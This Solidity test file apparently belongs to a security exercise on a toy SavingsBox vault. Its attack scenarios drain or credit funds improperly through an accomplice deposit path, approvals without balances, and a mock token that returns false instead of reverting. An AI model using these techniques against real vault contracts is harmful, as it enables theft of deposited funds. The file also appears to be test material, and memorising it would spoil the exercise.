// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {IERC20} from "../src/IERC20.sol";
import {SavingsBox} from "../src/SavingsBox.sol";

/// Records the savings in the name of an accomplice, through the other way in.
contract AsAPresent is Scenario {
    function exploit() internal override {
        address accomplice = makeAddr("accomplice");
        box.saveFor(accomplice, 1000 ether);
        vm.stopPrank();
        vm.startPrank(accomplice, accomplice);
        box.takeOut(1000 ether);
        token.transfer(attacker, 1000 ether);
    }
}

/// Approves tokens that are not there, which a look at the allowance would not notice.
contract ApprovedButEmpty is Scenario {
    function exploit() internal override {
        token.approve(address(box), type(uint256).max);
        box.save(1000 ether);
        box.takeOut(1000 ether);
    }
}

/// The same box with another token that only answers `false`: the box must not rely on this one token.
contract AnotherQuietToken is Scenario {
    function exploit() internal override {
        QuietToken other = new QuietToken();
        SavingsBox second = new SavingsBox(IERC20(address(other)));
        other.mint(bob, 1000 ether);
        vm.stopPrank();
        vm.startPrank(bob);
        other.approve(address(second), 1000 ether);
        second.save(1000 ether);
        vm.stopPrank();
        vm.startPrank(attacker, attacker);
        other.approve(address(second), type(uint256).max);
        second.save(1000 ether);
        second.takeOut(1000 ether);
        // The scenario looks at these.
        token = IERC20(address(other));
        box = second;
    }
}

/// Has the tokens and has approved them, but the token does not let this account send.
contract BarredFromSending is Scenario {
    function exploit() internal override {
        QuietToken other = new QuietToken();
        SavingsBox second = new SavingsBox(IERC20(address(other)));
        other.mint(bob, 1000 ether);
        other.mint(attacker, 1000 ether);
        other.bar(attacker);
        vm.stopPrank();
        vm.startPrank(bob);
        other.approve(address(second), 1000 ether);
        second.save(1000 ether);
        vm.stopPrank();
        vm.startPrank(attacker, attacker);
        other.approve(address(second), 1000 ether);
        second.save(1000 ether);
        second.takeOut(1000 ether);
        token = IERC20(address(other));
        box = second;
    }
}

contract QuietToken {
    mapping(address => bool) public barred;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function bar(address who) external {
        barred[who] = true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        return _move(msg.sender, to, amount);
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (barred[from] || allowance[from][msg.sender] < amount || balanceOf[from] < amount) return false;
        allowance[from][msg.sender] -= amount;
        return _move(from, to, amount);
    }

    function _move(address from, address to, uint256 amount) private returns (bool) {
        if (balanceOf[from] < amount) return false;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}
